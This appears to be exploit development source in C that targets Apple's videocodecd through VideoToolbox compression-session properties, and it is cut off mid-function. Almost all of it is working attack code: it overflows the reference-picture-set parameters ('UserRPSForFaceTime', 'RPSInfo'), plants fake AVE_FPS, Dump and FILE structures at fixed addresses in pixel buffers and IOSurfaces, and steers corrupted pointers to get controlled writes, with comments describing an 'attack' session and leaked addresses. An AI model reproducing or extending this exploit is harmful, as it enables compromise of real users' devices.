// h9_probe.c - RPS overflow via VTCompressionSession (H264 -> videocodecd)
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <dlfcn.h>
#include <sys/mman.h>
#include <VideoToolbox/VideoToolbox.h>
#include <CoreVideo/CoreVideo.h>
#include <CoreMedia/CoreMedia.h>

static char g_last[4096];

static void run_overflow(int nDPB, int use_hevc, int set_flag) {
    VTCompressionSessionRef session = NULL;
    CMVideoCodecType codec = use_hevc ? kCMVideoCodecType_HEVC : kCMVideoCodecType_H264;
    OSStatus st = VTCompressionSessionCreate(
        kCFAllocatorDefault, 1920, 1080, codec,
        NULL, NULL, NULL, NULL, NULL, &session);
    if (st != noErr || !session) {
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
                 "session %d ", st);
        return;
    }
    CVPixelBufferRef pixel = NULL;
    CVPixelBufferCreate(kCFAllocatorDefault, 1920, 1080,
        kCVPixelFormatType_420YpCbCr8BiPlanarFullRange, NULL, &pixel);
    if (!pixel) { VTCompressionSessionInvalidate(session); return; }

    CFMutableArrayRef deltas = CFArrayCreateMutable(NULL, 0, &kCFTypeArrayCallBacks);
    for (int i = 0; i < nDPB; i++) {
        int16_t v = (i == 0) ? (int16_t)0x4242 : (int16_t)(0x4000 + i);
        CFNumberRef num = CFNumberCreate(NULL, kCFNumberShortType, &v);
        CFArrayAppendValue(deltas, num);
        CFRelease(num);
    }
    CFMutableDictionaryRef rps = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int32_t nn = nDPB + 4;
    CFNumberRef nnn = CFNumberCreate(NULL, kCFNumberIntType, &nn);
    CFDictionarySetValue(rps, CFSTR("NumNegativePics"), nnn);
    CFDictionarySetValue(rps, CFSTR("DeltaPOCS0Minus1"), deltas);
    if (set_flag) {
        CFDictionarySetValue(rps, CFSTR("ShortTermRefPicSetSPSFlag"), kCFBooleanFalse);
    }
    CFRelease(nnn);
    CFMutableDictionaryRef fprops = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFDictionarySetValue(fprops, CFSTR("RPSInfo"), rps);

    CMTime pts = CMTimeMake(1, 30);
    CMTime dur = CMTimeMake(1, 30);
    VTEncodeInfoFlags eflags;
    st = VTCompressionSessionEncodeFrame(session, pixel, pts, dur, fprops, NULL, &eflags);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
             "%s flag=%d nDPB=%d rc=%d ", use_hevc ? "HEVC" : "H264", set_flag, nDPB, st);
    VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
    CMTime pts2 = CMTimeMake(2, 30);
    st = VTCompressionSessionEncodeFrame(session, pixel, pts2, dur, NULL, NULL, &eflags);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
             "post rc=%d ", st);

    CFRelease(fprops); CFRelease(rps); CFRelease(deltas);
    CVPixelBufferRelease(pixel);
    VTCompressionSessionInvalidate(session);
    CFRelease(session);
}

const char *b27_h9_probe(double mode) {
    g_last[0] = 0;
    snprintf(g_last, sizeof g_last, "h9: ");
    if (mode < 0.5) {
        for (int n = 32; n <= 320; n += 64) run_overflow(n, 0, 0);
    } else {
        run_overflow(500, 0, 0);
    }
    return g_last;
}

const char *b27_h9_probe2(double mode, double codec, double flag) {
    g_last[0] = 0;
    snprintf(g_last, sizeof g_last, "h9b: ");
    int use_hevc = codec >= 0.5;
    int set_flag = flag >= 0.5;
    if (mode < 0.5) {
        for (int n = 32; n <= 320; n += 64) run_overflow(n, use_hevc, set_flag);
    } else {
        run_overflow(500, use_hevc, set_flag);
    }
    return g_last;
}

// A17-style session-level property: VTSessionSetProperties(session,
//   {"UserRPSForFaceTime": [ {NumNegativePics: neg, DeltaPOCS0Minus1: [...] , ...} ]})
// then encode one frame. This is the path the A19 RPSInfo probe never tried.
static void run_session_props(int neg, int use_hevc, int entry, int has_marker, uint64_t marker,
                              int w, int h, OSType pixfmt) {
    VTCompressionSessionRef session = NULL;
    CMVideoCodecType codec = use_hevc ? kCMVideoCodecType_HEVC : kCMVideoCodecType_H264;
    OSStatus st = VTCompressionSessionCreate(
        kCFAllocatorDefault, w, h, codec,
        NULL, NULL, NULL, NULL, NULL, &session);
    if (st != noErr || !session) {
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
                 "sess create %d ", st);
        return;
    }
    CVPixelBufferRef pixel = NULL;
    CVPixelBufferCreate(kCFAllocatorDefault, w, h, pixfmt, NULL, &pixel);
    if (!pixel) { VTCompressionSessionInvalidate(session); return; }

    // A17 H9 create_enc() preamble: the FaceTime user-ref mode must be on
    // before UserRPSForFaceTime is parsed.
    int thirty = 30;
    CFNumberRef n30 = CFNumberCreate(NULL, kCFNumberIntType, &thirty);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanFalse);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_MaxKeyFrameInterval, n30);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_ExpectedFrameRate, n30);
    OSStatus enf = VTSessionSetProperty(session, CFSTR("EnableUserRefForFacetime"), kCFBooleanTrue);
    CFRelease(n30);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
             "urf=0x%x ", enf);

    CFMutableArrayRef deltas = CFArrayCreateMutable(NULL, (CFIndex)neg, &kCFTypeArrayCallBacks);
    for (int i = 0; i < neg; i++) {
        int16_t v = (int16_t)0x4141;
        if (has_marker && i >= entry && i < entry + 4) {
            v = (int16_t)((marker >> (16 * (i - entry))) & 0xFFFF);
        }
        CFNumberRef num = CFNumberCreate(NULL, kCFNumberShortType, &v);
        CFArrayAppendValue(deltas, num);
        CFRelease(num);
    }
    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int32_t negv = neg, posv = 0, used = 0xFFFF;
    CFNumberRef nn = CFNumberCreate(NULL, kCFNumberIntType, &negv);
    CFNumberRef pn = CFNumberCreate(NULL, kCFNumberIntType, &posv);
    CFNumberRef un = CFNumberCreate(NULL, kCFNumberIntType, &used);
    CFDictionarySetValue(d, CFSTR("InterRefPicSetPredictionFlag"), kCFBooleanFalse);
    CFDictionarySetValue(d, CFSTR("NumNegativePics"), nn);
    CFDictionarySetValue(d, CFSTR("NumPositivePics"), pn);
    CFDictionarySetValue(d, CFSTR("DeltaPOCS0Minus1"), deltas);
    CFDictionarySetValue(d, CFSTR("UsedByCurrPicS0Flag"), un);
    CFRelease(nn); CFRelease(pn); CFRelease(un);

    const void *arrv[1] = { d };
    CFArrayRef batch = CFArrayCreate(NULL, arrv, 1, &kCFTypeArrayCallBacks);
    const void *pk[1] = { CFSTR("UserRPSForFaceTime") };
    const void *pv[1] = { batch };
    CFDictionaryRef props = CFDictionaryCreate(NULL, pk, pv, 1,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    st = VTSessionSetProperties(session, props);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
             "%s neg=%d set=0x%x ", use_hevc ? "HEVC" : "H264", neg, st);

    CMTime pts = CMTimeMake(1, 30);
    CMTime dur = CMTimeMake(1, 30);
    VTEncodeInfoFlags eflags;
    st = VTCompressionSessionEncodeFrame(session, pixel, pts, dur, NULL, NULL, &eflags);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
             "enc=0x%x ", st);
    VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);

    CFRelease(props); CFRelease(batch); CFRelease(d); CFRelease(deltas);
    CVPixelBufferRelease(pixel);
    VTCompressionSessionInvalidate(session);
    CFRelease(session);
}

const char *b27_h9_session(double neg, double codec) {
    g_last[0] = 0;
    snprintf(g_last, sizeof g_last, "h9s: ");
    run_session_props((int)neg, codec >= 0.5, 0, 0, 0,
                      1920, 1080, kCVPixelFormatType_420YpCbCr8BiPlanarFullRange);
    return g_last;
}

const char *b27_h9_layout(double neg, double entry) {
    g_last[0] = 0;
    snprintf(g_last, sizeof g_last, "h9l: ");
    run_session_props((int)neg, 1, (int)entry, 1, 0x4242424242424242ULL,
                      1920, 1080, kCVPixelFormatType_420YpCbCr8BiPlanarFullRange);
    return g_last;
}

const char *b27_h9_geom(double w, double h, double bgra) {
    g_last[0] = 0;
    snprintf(g_last, sizeof g_last, "h9g: ");
    run_session_props(12034, 1, 12030, 1, 0x4242424242424242ULL,
                      (int)w, (int)h,
                      bgra >= 0.5 ? (OSType)kCVPixelFormatType_32BGRA
                                  : (OSType)kCVPixelFormatType_420YpCbCr8BiPlanarFullRange);
    return g_last;
}

const char *b27_h9_fps_ptr(double hi, double lo) {
    g_last[0] = 0;
    uint64_t ptr = ((uint64_t)hi << 32) | (uint32_t)lo;
    snprintf(g_last, sizeof g_last, "h9p: fps=0x%llx ", (unsigned long long)ptr);
    run_session_props(12026, 1, 12022, 1, ptr,
                      1920, 1080, kCVPixelFormatType_420YpCbCr8BiPlanarFullRange);
    return g_last;
}

// Same-VA test: pass the app's own pixel-buffer base (or base+off) as the
// fake AVE_FPS pointer. If videocodecd maps the same surface at the same VA,
// AVE_FPS::Uninit will zero the marker fields and h9SelfCheck will see it.
static CVPixelBufferRef g_self_pb = NULL;
static uint64_t g_self_base = 0;
static uint64_t g_self_fps = 0;

const char *b27_h9_selfptr(double off) {
    g_last[0] = 0;
    if (g_self_pb) { CVPixelBufferRelease(g_self_pb); g_self_pb = NULL; }
    g_self_base = 0; g_self_fps = 0;

    CVPixelBufferRef pb = NULL;
    CVReturn cvr = CVPixelBufferCreate(kCFAllocatorDefault, 1920, 1080,
        kCVPixelFormatType_420YpCbCr8BiPlanarFullRange, NULL, &pb);
    if (cvr != kCVReturnSuccess || !pb) {
        snprintf(g_last, sizeof g_last, "h9sp: pb 0x%x", cvr);
        return g_last;
    }
    CVPixelBufferLockBaseAddress(pb, 0);
    uint8_t *b0 = (uint8_t *)CVPixelBufferGetBaseAddressOfPlane(pb, 0);
    size_t h0 = CVPixelBufferGetHeightOfPlane(pb, 0);
    size_t r0 = CVPixelBufferGetBytesPerRowOfPlane(pb, 0);
    if (!b0 || (size_t)off + 0x60 > h0 * r0) {
        CVPixelBufferUnlockBaseAddress(pb, 0);
        CVPixelBufferRelease(pb);
        return "h9sp: off range";
    }
    memset(b0, 0xAA, h0 * r0);
    uint64_t base = (uint64_t)(uintptr_t)b0;
    uint64_t fps = base + (uint64_t)off;
    uint8_t *f = (uint8_t *)(uintptr_t)fps;
    memset(f, 0, 0x60);
    *(uint32_t *)(f + 0x00) = 0x11223344;
    *(uint32_t *)(f + 0x08) = 1;          // capacity
    *(uint64_t *)(f + 0x10) = 0;          // samples (NULL is safe)
    *(uint32_t *)(f + 0x28) = 0x55667788; // index marker
    CVPixelBufferUnlockBaseAddress(pb, 0);

    g_self_pb = pb;
    g_self_base = base;
    g_self_fps = fps;
    snprintf(g_last, sizeof g_last, "h9sp: base=0x%llx off=0x%llx fps=0x%llx ",
             (unsigned long long)base, (unsigned long long)(uint64_t)off,
             (unsigned long long)fps);

    VTCompressionSessionRef session = NULL;
    OSStatus st = VTCompressionSessionCreate(
        kCFAllocatorDefault, 1920, 1080, kCMVideoCodecType_HEVC,
        NULL, NULL, NULL, NULL, NULL, &session);
    if (st != noErr || !session) {
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "sess=0x%x", st);
        return g_last;
    }
    int thirty = 30;
    CFNumberRef n30 = CFNumberCreate(NULL, kCFNumberIntType, &thirty);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanFalse);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_MaxKeyFrameInterval, n30);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_ExpectedFrameRate, n30);
    VTSessionSetProperty(session, CFSTR("EnableUserRefForFacetime"), kCFBooleanTrue);
    CFRelease(n30);

    int neg = 12026;
    CFMutableArrayRef deltas = CFArrayCreateMutable(NULL, neg, &kCFTypeArrayCallBacks);
    for (int i = 0; i < neg; i++) {
        int16_t v = (int16_t)0x4141;
        if (i >= 12022 && i < 12026)
            v = (int16_t)((fps >> (16 * (i - 12022))) & 0xFFFF);
        CFNumberRef num = CFNumberCreate(NULL, kCFNumberShortType, &v);
        CFArrayAppendValue(deltas, num);
        CFRelease(num);
    }
    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int32_t negv = neg, posv = 0, used = 0xFFFF;
    CFNumberRef nn = CFNumberCreate(NULL, kCFNumberIntType, &negv);
    CFNumberRef pn = CFNumberCreate(NULL, kCFNumberIntType, &posv);
    CFNumberRef un = CFNumberCreate(NULL, kCFNumberIntType, &used);
    CFDictionarySetValue(d, CFSTR("InterRefPicSetPredictionFlag"), kCFBooleanFalse);
    CFDictionarySetValue(d, CFSTR("NumNegativePics"), nn);
    CFDictionarySetValue(d, CFSTR("NumPositivePics"), pn);
    CFDictionarySetValue(d, CFSTR("DeltaPOCS0Minus1"), deltas);
    CFDictionarySetValue(d, CFSTR("UsedByCurrPicS0Flag"), un);
    CFRelease(nn); CFRelease(pn); CFRelease(un);
    const void *arrv[1] = { d };
    CFArrayRef batch = CFArrayCreate(NULL, arrv, 1, &kCFTypeArrayCallBacks);
    const void *pk[1] = { CFSTR("UserRPSForFaceTime") };
    const void *pv[1] = { batch };
    CFDictionaryRef props = CFDictionaryCreate(NULL, pk, pv, 1,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    st = VTSessionSetProperties(session, props);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "set=0x%x ", st);

    CMTime pts = CMTimeMake(1, 30);
    CMTime dur = CMTimeMake(1, 30);
    VTEncodeInfoFlags eflags;
    st = VTCompressionSessionEncodeFrame(session, pb, pts, dur, NULL, NULL, &eflags);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "enc=0x%x ", st);
    VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
    CFRelease(props); CFRelease(batch); CFRelease(d); CFRelease(deltas);

    // Finalize the session: this is where AVE_FPS::Uninit dereferences the
    // pointer from entries 12022..12025.
    VTCompressionSessionInvalidate(session);
    CFRelease(session);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "done");
    return g_last;
}

const char *b27_h9_selfcheck(void) {
    g_last[0] = 0;
    if (!g_self_pb || !g_self_fps) return "h9sc: no pb";
    CVPixelBufferLockBaseAddress(g_self_pb, 0);
    uint8_t *f = (uint8_t *)(uintptr_t)g_self_fps;
    uint64_t q0 = 0, q8 = 0, q10 = 0, q18 = 0, q28 = 0, q48 = 0;
    memcpy(&q0, f + 0x00, 8);
    memcpy(&q8, f + 0x08, 8);
    memcpy(&q10, f + 0x10, 8);
    memcpy(&q18, f + 0x18, 8);
    memcpy(&q28, f + 0x28, 8);
    memcpy(&q48, f + 0x48, 8);
    CVPixelBufferUnlockBaseAddress(g_self_pb, 0);
    snprintf(g_last, sizeof g_last,
             "h9sc: base=0x%llx fps=0x%llx q0=0x%llx q8=0x%llx q10=0x%llx q18=0x%llx q28=0x%llx q48=0x%llx",
             (unsigned long long)g_self_base, (unsigned long long)g_self_fps,
             (unsigned long long)q0, (unsigned long long)q8,
             (unsigned long long)q10, (unsigned long long)q18,
             (unsigned long long)q28, (unsigned long long)q48);
    return g_last;
}

// Fixed-VA surface test: create an IOSurface at a chosen address X, pass it
// as the frame pixel buffer, and point DUMP_ENTRY at X. If videocodecd maps
// the surface at X, the fake Dump is readable; otherwise it faults at X+0x98.
static void *g_fv_map = NULL;
static size_t g_fv_size = 0;
static CFTypeRef g_fv_surf = NULL;
static CVPixelBufferRef g_fv_pb = NULL;
static uint64_t g_fv_x = 0;

static int make_surface_at(uint64_t x, size_t size, int w, int h, CFTypeRef *out) {
    void *ih = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!ih) ih = dlopen("/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!ih) return -1;
    CFTypeRef (*sc)(CFDictionaryRef) = (CFTypeRef (*)(CFDictionaryRef))dlsym(ih, "IOSurfaceCreate");
    if (!sc) return -2;
    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    long long v;
#define FVSET(key, val) do { \
        v = (long long)(val); \
        CFNumberRef n = CFNumberCreate(NULL, kCFNumberLongLongType, &v); \
        CFDictionarySetValue(d, CFSTR(key), n); \
        CFRelease(n); \
    } while (0)
    FVSET("IOSurfaceAddress", x);
    FVSET("IOSurfaceAllocSize", size);
    FVSET("IOSurfaceWidth", w);
    FVSET("IOSurfaceHeight", h);
    FVSET("IOSurfaceBytesPerElement", 4);
    FVSET("IOSurfaceBytesPerRow", (long long)w * 4);
    FVSET("IOSurfacePixelFormat", 0x42475241);
#undef FVSET
    CFTypeRef s = sc(d);
    CFRelease(d);
    if (!s) return -3;
    *out = s;
    return 0;
}

const char *b27_h9_fixedva(double hi, double lo, double wd, double hd, double mode_d) {
    int mode = (int)mode_d;
    int w = (int)wd, h = (int)hd;
    if (w <= 0 || h <= 0) { w = 512; h = 512; }
    uint64_t x = ((uint64_t)hi << 32) | (uint32_t)lo;
    g_last[0] = 0;
    if (x == 0 || (x & 0x3fff)) return "h9fv: x must be 16K aligned";
    size_t size = (size_t)w * (size_t)h * 4;
    size = (size + 0x3fff) & ~(size_t)0x3fff;

    if (g_fv_pb) { CVPixelBufferRelease(g_fv_pb); g_fv_pb = NULL; }
    if (g_fv_surf) { CFRelease(g_fv_surf); g_fv_surf = NULL; }
    if (g_fv_map) { munmap(g_fv_map, g_fv_size); g_fv_map = NULL; }

    void *p = mmap((void *)(uintptr_t)x, size, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANON | MAP_FIXED, -1, 0);
    if (p == MAP_FAILED || (uintptr_t)p != x) {
        snprintf(g_last, sizeof g_last, "h9fv: mmap x=0x%llx errno=%d got=%p",
                 (unsigned long long)x, errno, p);
        return g_last;
    }
    g_fv_map = p;
    g_fv_size = size;
    g_fv_x = x;

    memset(p, 0xBB, size);
    memset(p, 0, 0x400);
    if (mode == 0) {
        // Null sink: AVE_Dump_WriteInput reads [Dump+0x98]=0 and returns.
        *(uint64_t *)((uint8_t *)p + 0x30) = 0;
        *(uint64_t *)((uint8_t *)p + 0x98) = 0;
    } else {
        // Fake Dump + FILE, target inside the same surface.
        *(uint32_t *)((uint8_t *)p + 0x0c) = 1;
        *(uint64_t *)((uint8_t *)p + 0x30) = 0;
        *(uint64_t *)((uint8_t *)p + 0x98) = x + 0x100;
        uint8_t *file = (uint8_t *)p + 0x100;
        *(uint64_t *)(file + 0x00) = x + 0x2000;   // _p target
        *(uint32_t *)(file + 0x0c) = 0x00100000;   // _w
        *(uint32_t *)(file + 0x10) = 0x0008;       // __SWR
        *(uint64_t *)(file + 0x68) = x + 0x200;    // _extra
        memset((uint8_t *)p + 0x200, 0, 0x100);
        if (size > 0x3000) memset((uint8_t *)p + 0x2000, 0, 0x1000);
    }

    CFTypeRef surf = NULL;
    int mr = make_surface_at(x, size, w, h, &surf);
    if (mr != 0 || !surf) {
        snprintf(g_last, sizeof g_last, "h9fv: surf rc=%d", mr);
        return g_last;
    }
    g_fv_surf = surf;

    CVPixelBufferRef pb = NULL;
    CVReturn cvr = CVPixelBufferCreateWithIOSurface(kCFAllocatorDefault,
                                                    (IOSurfaceRef)surf, NULL, &pb);
    if (cvr != kCVReturnSuccess || !pb) {
        snprintf(g_last, sizeof g_last, "h9fv: pb 0x%x", cvr);
        return g_last;
    }
    g_fv_pb = pb;
    void *abase = CVPixelBufferGetBaseAddress(pb);
    void *sbase = NULL;
    {
        void *ih2 = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
        if (!ih2) ih2 = dlopen("/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
        if (ih2) {
            void *(*gb)(void *) = (void *(*)(void *))dlsym(ih2, "IOSurfaceGetBaseAddress");
            if (gb) sbase = gb((void *)surf);
        }
    }
    snprintf(g_last, sizeof g_last, "h9fv: mode=%d x=0x%llx size=0x%zx sbase=%p abase=%p ",
             mode, (unsigned long long)x, size, sbase, abase);

    VTCompressionSessionRef session = NULL;
    OSStatus st = VTCompressionSessionCreate(
        kCFAllocatorDefault, w, h, kCMVideoCodecType_HEVC,
        NULL, NULL, NULL, NULL, NULL, &session);
    if (st != noErr || !session) {
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "sess=0x%x", st);
        return g_last;
    }
    int thirty = 30;
    CFNumberRef n30 = CFNumberCreate(NULL, kCFNumberIntType, &thirty);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanFalse);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_MaxKeyFrameInterval, n30);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_ExpectedFrameRate, n30);
    VTSessionSetProperty(session, CFSTR("EnableUserRefForFacetime"), kCFBooleanTrue);
    CFRelease(n30);

    int neg = 12034;
    CFMutableArrayRef deltas = CFArrayCreateMutable(NULL, neg, &kCFTypeArrayCallBacks);
    for (int i = 0; i < neg; i++) {
        int16_t v = (int16_t)0x4141;
        if (i >= 12030 && i < 12034)
            v = (int16_t)((x >> (16 * (i - 12030))) & 0xFFFF);
        CFNumberRef num = CFNumberCreate(NULL, kCFNumberShortType, &v);
        CFArrayAppendValue(deltas, num);
        CFRelease(num);
    }
    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int32_t negv = neg, posv = 0, used = 0xFFFF;
    CFNumberRef nv = CFNumberCreate(NULL, kCFNumberIntType, &negv);
    CFNumberRef pv = CFNumberCreate(NULL, kCFNumberIntType, &posv);
    CFNumberRef uv = CFNumberCreate(NULL, kCFNumberIntType, &used);
    CFDictionarySetValue(d, CFSTR("InterRefPicSetPredictionFlag"), kCFBooleanFalse);
    CFDictionarySetValue(d, CFSTR("NumNegativePics"), nv);
    CFDictionarySetValue(d, CFSTR("NumPositivePics"), pv);
    CFDictionarySetValue(d, CFSTR("DeltaPOCS0Minus1"), deltas);
    CFDictionarySetValue(d, CFSTR("UsedByCurrPicS0Flag"), uv);
    CFRelease(nv); CFRelease(pv); CFRelease(uv);
    const void *arrv[1] = { d };
    CFArrayRef batch = CFArrayCreate(NULL, arrv, 1, &kCFTypeArrayCallBacks);
    const void *pk[1] = { CFSTR("UserRPSForFaceTime") };
    const void *pv2[1] = { batch };
    CFDictionaryRef props = CFDictionaryCreate(NULL, pk, pv2, 1,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    st = VTSessionSetProperties(session, props);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "set=0x%x ", st);

    CMTime pts = CMTimeMake(1, 30);
    CMTime dur = CMTimeMake(1, 30);
    VTEncodeInfoFlags eflags;
    st = VTCompressionSessionEncodeFrame(session, pb, pts, dur, NULL, NULL, &eflags);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "enc=0x%x ", st);
    VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
    CFRelease(props); CFRelease(batch); CFRelease(d); CFRelease(deltas);
    VTCompressionSessionInvalidate(session);
    CFRelease(session);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "done");
    return g_last;
}

const char *b27_h9_fixcheck(void) {
    g_last[0] = 0;
    if (!g_fv_map) return "h9fc: no map";
    uint8_t *p = (uint8_t *)g_fv_map;
    uint64_t q0 = 0, q8 = 0, qp = 0;
    if (g_fv_size > 0x2010) {
        memcpy(&q0, p + 0x2000, 8);
        memcpy(&q8, p + 0x2008, 8);
    }
    if (g_fv_size > 0x18) memcpy(&qp, p + 0x10, 8);
    size_t bb = 0, nn = 0;
    for (size_t i = 0x2000; i < 0x3000 && i < g_fv_size; i++) {
        if (p[i] == 0xBB) bb++;
        else if (p[i] == 0) nn++;
    }
    snprintf(g_last, sizeof g_last,
             "h9fc: x=0x%llx tgt0=0x%llx tgt8=0x%llx bb=%zu zero=%zu",
             (unsigned long long)g_fv_x, (unsigned long long)q0,
             (unsigned long long)q8, bb, nn);
    return g_last;
}

// Two-step Phase C for A19: step 1 creates and starts a session (the AVE
// syslog then prints "AVE_Session_HEVC_Create Enter 0x..."), step 2 runs the
// RPS overflow on that same live session with the leaked session base.
static VTCompressionSessionRef g_atk_session = NULL;
static CVPixelBufferRef g_atk_pb = NULL;
static int g_mark_v = 0, g_mark0 = 0, g_mark1 = 0; // fake_fps marker window (entries 501..522)

const char *b27_h9_new_session_pat(double pat_d, double qhi_d, double qlo_d,
                                    double q2hi_d, double q2lo_d) {
    g_last[0] = 0;
    if (g_atk_session) {
        VTCompressionSessionInvalidate(g_atk_session);
        CFRelease(g_atk_session);
        g_atk_session = NULL;
    }
    if (g_atk_pb) { CVPixelBufferRelease(g_atk_pb); g_atk_pb = NULL; }

    int w = 64, h = 64;
    uint8_t pat = (uint8_t)pat_d;
    if (pat_d == -1.0) pat = 0xBB;
    uint64_t qword = 0, qword2 = 0;
    int set_qword = (qhi_d != -1.0 || qlo_d != -1.0);
    int set_qword2 = (q2hi_d != -1.0 || q2lo_d != -1.0);
    if (set_qword)
        qword = ((uint64_t)(uint32_t)qhi_d << 32) | (uint32_t)qlo_d;
    if (set_qword2)
        qword2 = ((uint64_t)(uint32_t)q2hi_d << 32) | (uint32_t)q2lo_d;

    VTCompressionSessionRef s = NULL;
    OSStatus st = VTCompressionSessionCreate(kCFAllocatorDefault, w, h,
        kCMVideoCodecType_HEVC, NULL, NULL, NULL, NULL, NULL, &s);
    if (st != noErr || !s) {
        snprintf(g_last, sizeof g_last, "h9ns: sess=0x%x", st);
        return g_last;
    }
    int thirty = 30;
    CFNumberRef n30 = CFNumberCreate(NULL, kCFNumberIntType, &thirty);
    VTSessionSetProperty(s, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
    VTSessionSetProperty(s, kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanFalse);
    VTSessionSetProperty(s, kVTCompressionPropertyKey_MaxKeyFrameInterval, n30);
    VTSessionSetProperty(s, kVTCompressionPropertyKey_ExpectedFrameRate, n30);
    OSStatus enf = VTSessionSetProperty(s, CFSTR("EnableUserRefForFacetime"), kCFBooleanTrue);
    CFRelease(n30);

    CVPixelBufferRef pb = NULL;
    CVPixelBufferCreate(kCFAllocatorDefault, w, h,
        kCVPixelFormatType_420YpCbCr8BiPlanarFullRange, NULL, &pb);
    if (!pb) {
        VTCompressionSessionInvalidate(s);
        CFRelease(s);
        snprintf(g_last, sizeof g_last, "h9ns: pb failed");
        return g_last;
    }
    CVPixelBufferLockBaseAddress(pb, 0);
    size_t planes = CVPixelBufferGetPlaneCount(pb);
    if (planes == 0) {
        uint8_t *b = (uint8_t *)CVPixelBufferGetBaseAddress(pb);
        size_t bp = CVPixelBufferGetBytesPerRow(pb);
        if (b) { memset(b, pat, bp * h); if (set_qword && bp * h >= 8) memcpy(b, &qword, 8); if (set_qword2 && bp * h >= 16) memcpy(b + 8, &qword2, 8); }
    } else {
        for (size_t i = 0; i < planes; i++) {
            uint8_t *b = (uint8_t *)CVPixelBufferGetBaseAddressOfPlane(pb, i);
            size_t bp = CVPixelBufferGetBytesPerRowOfPlane(pb, i);
            size_t hp = CVPixelBufferGetHeightOfPlane(pb, i);
            if (b) { memset(b, pat, bp * hp); if (set_qword && i == 0 && bp * hp >= 8) memcpy(b, &qword, 8); if (set_qword2 && i == 0 && bp * hp >= 16) memcpy(b + 8, &qword2, 8); }
        }
    }
    CVPixelBufferUnlockBaseAddress(pb, 0);

    g_atk_session = s;
    g_atk_pb = pb;
    snprintf(g_last, sizeof g_last,
             "h9ns: sess=%p pb=%p urf=0x%x pat=0x%x qword=%d", s, pb, enf, pat, set_qword);
    return g_last;
}

const char *b27_h9_new_session(void) {
    return b27_h9_new_session_pat(0, -1, -1, -1, -1);
}

static void h9_fill_entries(CFMutableArrayRef deltas, int neg, uint64_t array_base, uint64_t fake_dump,
                            uint64_t fake_file, uint64_t fake_extra, uint64_t fake_fps, uint64_t target,
                            int fps_zero, int dump_zero) {
    for (int i = 0; i < neg; i++) {
        int16_t v = 0;
        if (i == 11992) v = (int16_t)0x7768;
        if (i == 11994) v = 1;            // session+0x11CB8: skip Dump_Init/WriteHeader
        if (i == 206) v = 1;              // fake Dump +0x0C: sink flag bit0
        if (i == 224) v = (int16_t)(fake_file & 0xFFFF);   // fake Dump +0x30 (arg<=0 path)
        if (i == 225) v = (int16_t)((fake_file >> 16) & 0xFFFF);
        if (i == 226) v = (int16_t)((fake_file >> 32) & 0xFFFF);
        if (i == 227) v = (int16_t)((fake_file >> 48) & 0xFFFF);
        if (i == 12022) v = fps_zero ? 0 : (int16_t)(fake_fps & 0xFFFF);
        if (i == 12023) v = fps_zero ? 0 : (int16_t)((fake_fps >> 16) & 0xFFFF);
